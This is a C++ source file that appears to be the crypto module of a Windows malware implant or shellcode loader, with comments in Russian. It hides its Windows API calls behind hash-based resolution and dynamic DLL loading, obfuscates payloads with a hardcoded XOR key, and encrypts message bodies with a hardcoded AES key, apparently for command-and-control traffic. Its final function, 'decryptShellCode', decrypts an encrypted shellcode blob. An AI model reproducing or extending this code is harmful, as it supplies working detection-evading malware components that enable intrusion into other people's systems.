#include <windows.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <stdint.h>
#include <cstdio>

#include "crypto.h"
#include "crt/vector.h"
#include "crt/Mystring.h"
#include "mymemory.h"
#include "api_resolver/resolver.h"

static const BYTE KEY[4] = { 0x4A, 0x7B, 0x2C, 0x9D };

static const BYTE g_bodyKey[32] = {
    0x4a, 0x7b, 0x2c, 0x9d, 0x1e, 0x5f, 0x8a, 0x3b,
    0x7c, 0x2d, 0x9e, 0x4f, 0x6a, 0x1b, 0x8c, 0x3d,
    0x5e, 0x2f, 0x7a, 0x1c, 0x9b, 0x4d, 0x6e, 0x2a,
    0x8f, 0x1d, 0x7c, 0x3e, 0x5a, 0x2b, 0x9d, 0x4f,
};

#define DBG_LOG(fmt, ...) ((void)0)

static PVOID EnsureModuleLoaded(DWORD moduleHash) {
    PVOID base = GetModuleBaseByHash(moduleHash, false);
    if (base) return base;

    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return nullptr;

    typedef HMODULE (WINAPI *pLoadLibraryW)(LPCWSTR);
    pLoadLibraryW MyLoadLibraryW =
        (pLoadLibraryW)GetExportByHash(k32, H_LOADLIBRARYW);
    if (!MyLoadLibraryW) return nullptr;

    if (moduleHash == H_CRYPT32_DLL) return (PVOID)MyLoadLibraryW(L"crypt32.dll");
    if (moduleHash == H_BCRYPT_DLL)  return (PVOID)MyLoadLibraryW(L"bcrypt.dll");
    return nullptr;
}

static BYTE* vec_data(Vector<BYTE>& v) {
    return v.empty() ? nullptr : &v[0];
}
static const BYTE* vec_data(const Vector<BYTE>& v) {
    return v.empty() ? nullptr : &v[0];
}

static Vector<BYTE> xor_bytes(const Vector<BYTE>& data) {
    Vector<BYTE> out(data.size());
    for (usize i = 0; i < data.size(); ++i) {
        out[i] = data[i] ^ KEY[i % 4];
    }
    return out;
}

MyString base64_encode(const Vector<BYTE>& data) {
    if (data.empty()) return MyString();

    PVOID crypt = EnsureModuleLoaded(H_CRYPT32_DLL);
    if (!crypt) return MyString();

    pCryptBinaryToStringA MyCryptBinaryToStringA =
        (pCryptBinaryToStringA)GetExportByHash(crypt, H_CRYPTBINARYTOSTRINGA);
    if (!MyCryptBinaryToStringA) return MyString();

    DWORD len = 0;
    if (!MyCryptBinaryToStringA(
            vec_data(data), (DWORD)data.size(),
            CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
            nullptr, &len)) {
        return MyString();
    }

    char* buf = (char*)my_malloc(len + 1);
    if (!buf) return MyString();

    if (!MyCryptBinaryToStringA(
            vec_data(data), (DWORD)data.size(),
            CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
            buf, &len)) {
        my_free(buf);
        return MyString();
    }

    buf[len] = '\0';
    MyString out(buf, (usize)len);
    my_free(buf);
    return out;
}

Vector<BYTE> base64_decode(const MyString& b64) {
    if (b64.empty()) return Vector<BYTE>();

    PVOID crypt = EnsureModuleLoaded(H_CRYPT32_DLL);
    if (!crypt) return Vector<BYTE>();

    pCryptStringToBinaryA MyCryptStringToBinaryA =
        (pCryptStringToBinaryA)GetExportByHash(crypt, H_CRYPTSTRINGTOBINARYA);
    if (!MyCryptStringToBinaryA) return Vector<BYTE>();

    DWORD len = 0;
    if (!MyCryptStringToBinaryA(
            b64.c_str(), (DWORD)b64.size(),
            CRYPT_STRING_BASE64,
            nullptr, &len, nullptr, nullptr)) {
        return Vector<BYTE>();
    }

    Vector<BYTE> out((usize)len);
    if (!MyCryptStringToBinaryA(
            b64.c_str(), (DWORD)b64.size(),
            CRYPT_STRING_BASE64,
            vec_data(out), &len, nullptr, nullptr)) {
        return Vector<BYTE>();
    }

    return out;
}

MyString encode_payload(const MyString& plaintext) {
    if (plaintext.empty()) return MyString();

    Vector<BYTE> bytes;
    const char* p = plaintext.c_str();
    for (usize i = 0; i < plaintext.size(); ++i)
        bytes.push_back((BYTE)p[i]);

    Vector<BYTE> xored = xor_bytes(bytes);
    return base64_encode(xored);
}

MyString decode_payload(const MyString& base64_cipher) {
    Vector<BYTE> xored = base64_decode(base64_cipher);
    if (xored.empty()) return MyString();

    Vector<BYTE> bytes = xor_bytes(xored);
    if (bytes.empty()) return MyString();

    return MyString((const char*)&bytes[0], bytes.size());
}

static Vector<BYTE> pkcs7Pad(const Vector<BYTE>& data) {
    usize pad = 16 - (data.size() % 16);
    DBG_LOG("pkcs7Pad: in_size=%llu, pad=%llu", (unsigned long long)data.size(), (unsigned long long)pad);

    Vector<BYTE> out = data;

    for (usize i = 0; i < pad; ++i) {
        out.push_back((BYTE)pad);
    }

    DBG_LOG("pkcs7Pad: out_size=%llu", (unsigned long long)out.size());
    return out;
}

static bool pkcs7Unpad(Vector<BYTE>& data) {
    DBG_LOG("pkcs7Unpad: enter size=%llu, empty=%d, mod16=%llu",
            (unsigned long long)data.size(), (int)data.empty(), (unsigned long long)(data.size() % 16));

    if (data.empty() || data.size() % 16 != 0) {
        DBG_LOG("pkcs7Unpad: FAIL invalid size (%llu)", (unsigned long long)data.size());
        return false;
    }

    BYTE pad = data.back();
    DBG_LOG("pkcs7Unpad: last_byte (pad)=0x%02X (%u)", (unsigned int)pad, (unsigned int)pad);

    if (pad == 0 || pad > 16 || pad > data.size()) {
        DBG_LOG("pkcs7Unpad: FAIL pad out of range (%u) for size=%llu",
                (unsigned int)pad, (unsigned long long)data.size());
        return false;
    }

    for (usize i = 0; i < pad; ++i) {
        BYTE b = data[data.size() - 1 - i];
        if (b != pad) {
            DBG_LOG("pkcs7Unpad: FAIL mismatch at offset from end %llu: got 0x%02X (%u), expected 0x%02X (%u)",
                    (unsigned long long)i, (unsigned int)b, (unsigned int)b, (unsigned int)pad, (unsigned int)pad);
            return false;
        }
    }

    data.resize(data.size() - pad);
    DBG_LOG("pkcs7Unpad: OK new_size=%llu", (unsigned long long)data.size());
    return true;
}

MyString EncryptBody(const MyString& plaintext) {
    DBG_LOG("EncryptBody: enter plain_size=%llu", (unsigned long long)plaintext.size());

    Vector<BYTE> input;

    input.append(
        (const BYTE*)plaintext.c_str(),
        plaintext.size()
    );

    input = pkcs7Pad(input);
    DBG_LOG("EncryptBody: after pkcs7Pad size=%llu", (unsigned long long)input.size());
    if (input.size() >= 16) {
        DBG_LOG("EncryptBody: input_first16=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
                input[0], input[1], input[2], input[3],
                input[4], input[5], input[6], input[7],
                input[8], input[9], input[10], input[11],
                input[12], input[13], input[14], input[15]);
    }

    BYTE iv[16];
    BYTE iv_copy[16];

    NTSTATUS rngSt = BCryptGenRandom(
        NULL,
        iv,
        16,
        BCRYPT_USE_SYSTEM_PREFERRED_RNG
    );
    if (rngSt != 0) {
        DBG_LOG("EncryptBody: FAIL BCryptGenRandom st=0x%08X", (unsigned int)rngSt);
        return MyString("");
    }
    DBG_LOG("EncryptBody: IV=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
            iv[0], iv[1], iv[2], iv[3], iv[4], iv[5], iv[6], iv[7],
            iv[8], iv[9], iv[10], iv[11], iv[12], iv[13], iv[14], iv[15]);

    // BCryptEncrypt в режиме CBC модифицирует буфер iv по месту
    // (подставляет туда последний блок шифротекста для чейнинга),
    // поэтому сохраняем исходный IV ДО шифрования.
    my_memcpy(iv_copy, iv, 16);

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;

    NTSTATUS algSt = BCryptOpenAlgorithmProvider(
        &hAlg,
        BCRYPT_AES_ALGORITHM,
        NULL,
        0
    );
    if (algSt != 0) {
        DBG_LOG("EncryptBody: FAIL BCryptOpenAlgorithmProvider st=0x%08X", (unsigned int)algSt);
        return MyString("");
    }

    static const WCHAR kChainingModeCbc[] = L"ChainingModeCBC";
    NTSTATUS propSt = BCryptSetProperty(
        hAlg,
        BCRYPT_CHAINING_MODE,
        (PUCHAR)kChainingModeCbc,
        sizeof(kChainingModeCbc) - sizeof(WCHAR),
        0
    );
    if (propSt != 0) {
        DBG_LOG("EncryptBody: FAIL BCryptSetProperty st=0x%08X", (unsigned int)propSt);
        BCryptCloseAlgorithmProvider(hAlg, 0);
        return MyString("");
    }

    NTSTATUS keySt = BCryptGenerateSymmetricKey(
        hAlg,
        &hKey,
        NULL,
        0,
        (PUCHAR)g_bodyKey,
        32,
        0
    );
    if (keySt != 0) {
        DBG_LOG("EncryptBody: FAIL BCryptGenerateSymmetricKey st=0x%08X", (unsigned int)keySt);
        BCryptCloseAlgorithmProvider(hAlg, 0);
        return MyString("");
    }

    Vector<BYTE> ciphertext(input.size());

    ULONG outLen = 0;

    NTSTATUS st = BCryptEncrypt(
        hKey,
        input.data(),
        (ULONG)input.size(),
        NULL,
        iv,
        16,
        ciphertext.data(),
        (ULONG)ciphertext.size(),
        &outLen,
        0
    );

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);

    if (st != 0) {
        DBG_LOG("EncryptBody: FAIL BCryptEncrypt st=0x%08X, inLen=%u, ctBuf=%u",
                (unsigned int)st, (unsigned int)input.size(), (unsigned int)ciphertext.size());
        return MyString("");
    }
    DBG_LOG("EncryptBody: BCryptEncrypt OK outLen=%u", (unsigned int)outLen);
    if (outLen >= 16) {
        DBG_LOG("EncryptBody: ct_first16=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
                ciphertext[0], ciphertext[1], ciphertext[2], ciphertext[3],
                ciphertext[4], ciphertext[5], ciphertext[6], ciphertext[7],
                ciphertext[8], ciphertext[9], ciphertext[10], ciphertext[11],
                ciphertext[12], ciphertext[13], ciphertext[14], ciphertext[15]);
    }

    Vector<BYTE> result;

    result.append(iv_copy, 16);
    result.append(ciphertext.data(), outLen);
    DBG_LOG("EncryptBody: result size=%llu (16 IV + %u CT)", (unsigned long long)result.size(), (unsigned int)outLen);

    DWORD b64Len = 0;

    if (!CryptBinaryToStringA(
        result.data(),
        (DWORD)result.size(),
        CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
        NULL,
        &b64Len
    )) {
        DBG_LOG("EncryptBody: FAIL CryptBinaryToStringA(query) err=%lu", GetLastError());
        return MyString("");
    }

    Vector<char> b64(b64Len + 1);

    if (!CryptBinaryToStringA(
        result.data(),
        (DWORD)result.size(),
        CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
        b64.data(),
        &b64Len
    )) {
        DBG_LOG("EncryptBody: FAIL CryptBinaryToStringA(write) err=%lu", GetLastError());
        return MyString("");
    }

    DBG_LOG("EncryptBody: OK b64Len=%lu", (unsigned long)b64Len);
    // Используем конструктор с явной длиной: буфер b64 не гарантированно
    // оканчивается '\0', а strlen по нему читает за границу (UB).
    return MyString(b64.data(), b64Len);
}

MyString DecryptBody(const MyString& b64) {
    DBG_LOG("DecryptBody: enter b64_len=%llu, c_str_null=%d",
            (unsigned long long)b64.size(), (int)(b64.c_str() == nullptr));

    DWORD binLen = 0;

    if (!CryptStringToBinaryA(
        b64.c_str(),
        0,
        CRYPT_STRING_BASE64,
        NULL,
        &binLen,
        NULL,
        NULL
    )) {
        DBG_LOG("DecryptBody: FAIL CryptStringToBinaryA(query) err=%lu", GetLastError());
        return MyString("");
    }
    DBG_LOG("DecryptBody: binLen=%lu", (unsigned long)binLen);

    Vector<BYTE> raw(binLen);

    if (!CryptStringToBinaryA(
        b64.c_str(),
        0,
        CRYPT_STRING_BASE64,
        raw.data(),
        &binLen,
        NULL,
        NULL
    )) {
        DBG_LOG("DecryptBody: FAIL CryptStringToBinaryA(write) err=%lu", GetLastError());
        return MyString("");
    }
    DBG_LOG("DecryptBody: decoded binLen=%lu, raw.size()=%llu", (unsigned long)binLen, (unsigned long long)raw.size());

    if (binLen < 32 || (binLen - 16) % 16 != 0) {
        DBG_LOG("DecryptBody: FAIL invalid binLen=%lu (need >=32 and (binLen-16)%%16==0, rem=%lu)",
                (unsigned long)binLen, (unsigned long)((binLen >= 16) ? ((binLen - 16) % 16) : binLen));
        return MyString("");
    }

    BYTE* iv = raw.data();
    BYTE* ciphertext = raw.data() + 16;

    ULONG ctLen = binLen - 16;
    DBG_LOG("DecryptBody: ctLen=%lu, IV=%02X%02X%02X%02X%02X%02X%02X%02X...",
            (unsigned long)ctLen, iv[0], iv[1], iv[2], iv[3], iv[4], iv[5], iv[6], iv[7]);

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;

    NTSTATUS algSt = BCryptOpenAlgorithmProvider(
        &hAlg,
        BCRYPT_AES_ALGORITHM,
        NULL,
        0
    );
    if (algSt != 0) {
        DBG_LOG("DecryptBody: FAIL BCryptOpenAlgorithmProvider st=0x%08X", (unsigned int)algSt);
        return MyString("");
    }

    static const WCHAR kChainingModeCbc[] = L"ChainingModeCBC";
    NTSTATUS propSt = BCryptSetProperty(
        hAlg,
        BCRYPT_CHAINING_MODE,
        (PUCHAR)kChainingModeCbc,
        sizeof(kChainingModeCbc) - sizeof(WCHAR),
        0
    );
    if (propSt != 0) {
        DBG_LOG("DecryptBody: FAIL BCryptSetProperty st=0x%08X", (unsigned int)propSt);
        BCryptCloseAlgorithmProvider(hAlg, 0);
        return MyString("");
    }

    NTSTATUS keySt = BCryptGenerateSymmetricKey(
        hAlg,
        &hKey,
        NULL,
        0,
        (PUCHAR)g_bodyKey,
        32,
        0
    );
    if (keySt != 0) {
        DBG_LOG("DecryptBody: FAIL BCryptGenerateSymmetricKey st=0x%08X", (unsigned int)keySt);
        BCryptCloseAlgorithmProvider(hAlg, 0);
        return MyString("");
    }

    Vector<BYTE> plaintext(ctLen);

    ULONG outLen = 0;

    NTSTATUS st = BCryptDecrypt(
        hKey,
        ciphertext,
        ctLen,
        NULL,
        iv,
        16,
        plaintext.data(),
        (ULONG)plaintext.size(),
        &outLen,
        0
    );

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);

    if (st != 0) {
        DBG_LOG("DecryptBody: FAIL BCryptDecrypt st=0x%08X, ctLen=%lu, ptBuf=%llu",
                (unsigned int)st, (unsigned long)ctLen, (unsigned long long)plaintext.size());
        return MyString("");
    }
    DBG_LOG("DecryptBody: BCryptDecrypt OK outLen=%lu", (unsigned long)outLen);

    plaintext.resize(outLen);

    if (!pkcs7Unpad(plaintext)) {
        DBG_LOG("DecryptBody: FAIL pkcs7Unpad after BCryptDecrypt (outLen=%lu)", (unsigned long)outLen);
        return MyString("");
    }

    DBG_LOG("DecryptBody: OK final plain_size=%llu", (unsigned long long)plaintext.size());
    return MyString(
        (const char*)plaintext.data(),
        plaintext.size()
    );
}

Vector<BYTE> aesCbcDecrypt(
    const Vector<BYTE>& key,
    const Vector<BYTE>& iv,
    const Vector<BYTE>& ciphertext)
{
    Vector<BYTE> empty;

    if (key.size() != 32 || iv.size() != 16) return empty;
    if (ciphertext.empty() || ciphertext.size() % 16 != 0) return empty;

    PVOID bcrypt = EnsureModuleLoaded(H_BCRYPT_DLL);
    if (!bcrypt) return empty;

    pBCryptOpenAlgorithmProvider  MyOpen    = (pBCryptOpenAlgorithmProvider)  GetExportByHash(bcrypt, H_BCRYPTOPENALGORITHMPROVIDER);
    pBCryptCloseAlgorithmProvider MyClose   = (pBCryptCloseAlgorithmProvider) GetExportByHash(bcrypt, H_BCRYPTCLOSEALGORITHMPROVIDER);
    pBCryptSetProperty            MySetProp = (pBCryptSetProperty)            GetExportByHash(bcrypt, H_BCRYPTSETPROPERTY);
    pBCryptGenerateSymmetricKey   MyGenKey  = (pBCryptGenerateSymmetricKey)   GetExportByHash(bcrypt, H_BCRYPTGENERATESYMMETRICKEY);
    pBCryptDestroyKey             MyDestroy = (pBCryptDestroyKey)             GetExportByHash(bcrypt, H_BCRYPTDESTROYKEY);
    pBCryptDecrypt                MyDecrypt = (pBCryptDecrypt)                GetExportByHash(bcrypt, H_BCRYPTDECRYPT);

    if (!MyOpen || !MyClose || !MySetProp || !MyGenKey || !MyDestroy || !MyDecrypt)
        return empty;

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;

    NTSTATUS st = MyOpen(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (st != 0) return empty;

    static const WCHAR kChainingModeCbc[] = L"ChainingModeCBC";
    st = MySetProp(hAlg, BCRYPT_CHAINING_MODE,
                   (PUCHAR)kChainingModeCbc,
                   sizeof(kChainingModeCbc) - sizeof(WCHAR), 0);
    if (st != 0) {
        MyClose(hAlg, 0);
        return empty;
    }

    st = MyGenKey(hAlg, &hKey, NULL, 0,
                  (PUCHAR)vec_data(key), (ULONG)key.size(), 0);
    if (st != 0) {
        MyClose(hAlg, 0);
        return empty;
    }

    Vector<BYTE> ivCopy(iv);
    Vector<BYTE> result(ciphertext.size());
    ULONG cbResult = 0;

    st = MyDecrypt(
        hKey,
        (PUCHAR)vec_data(ciphertext), (ULONG)ciphertext.size(),
        NULL,
        (PUCHAR)vec_data(ivCopy), (ULONG)ivCopy.size(),
        (PUCHAR)vec_data(result), (ULONG)result.size(),
        &cbResult, 0);

    MyDestroy(hKey);
    MyClose(hAlg, 0);

    if (st != 0) return empty;

    if (cbResult < result.size()) {
        Vector<BYTE> trimmed((usize)cbResult);
        for (usize i = 0; i < (usize)cbResult; ++i)
            trimmed[i] = result[i];
        return trimmed;
    }
    return result;
}

Vector<BYTE> decryptShellCode(
    const MyString& key,
    const MyString& iv,
    const MyString& blob)
{
    Vector<BYTE> DecodeKey  = base64_decode(key);
    Vector<BYTE> DecodeIV   = base64_decode(iv);
    Vector<BYTE> DecodeBlob = base64_decode(blob);

    return aesCbcDecrypt(DecodeKey, DecodeIV, DecodeBlob);
}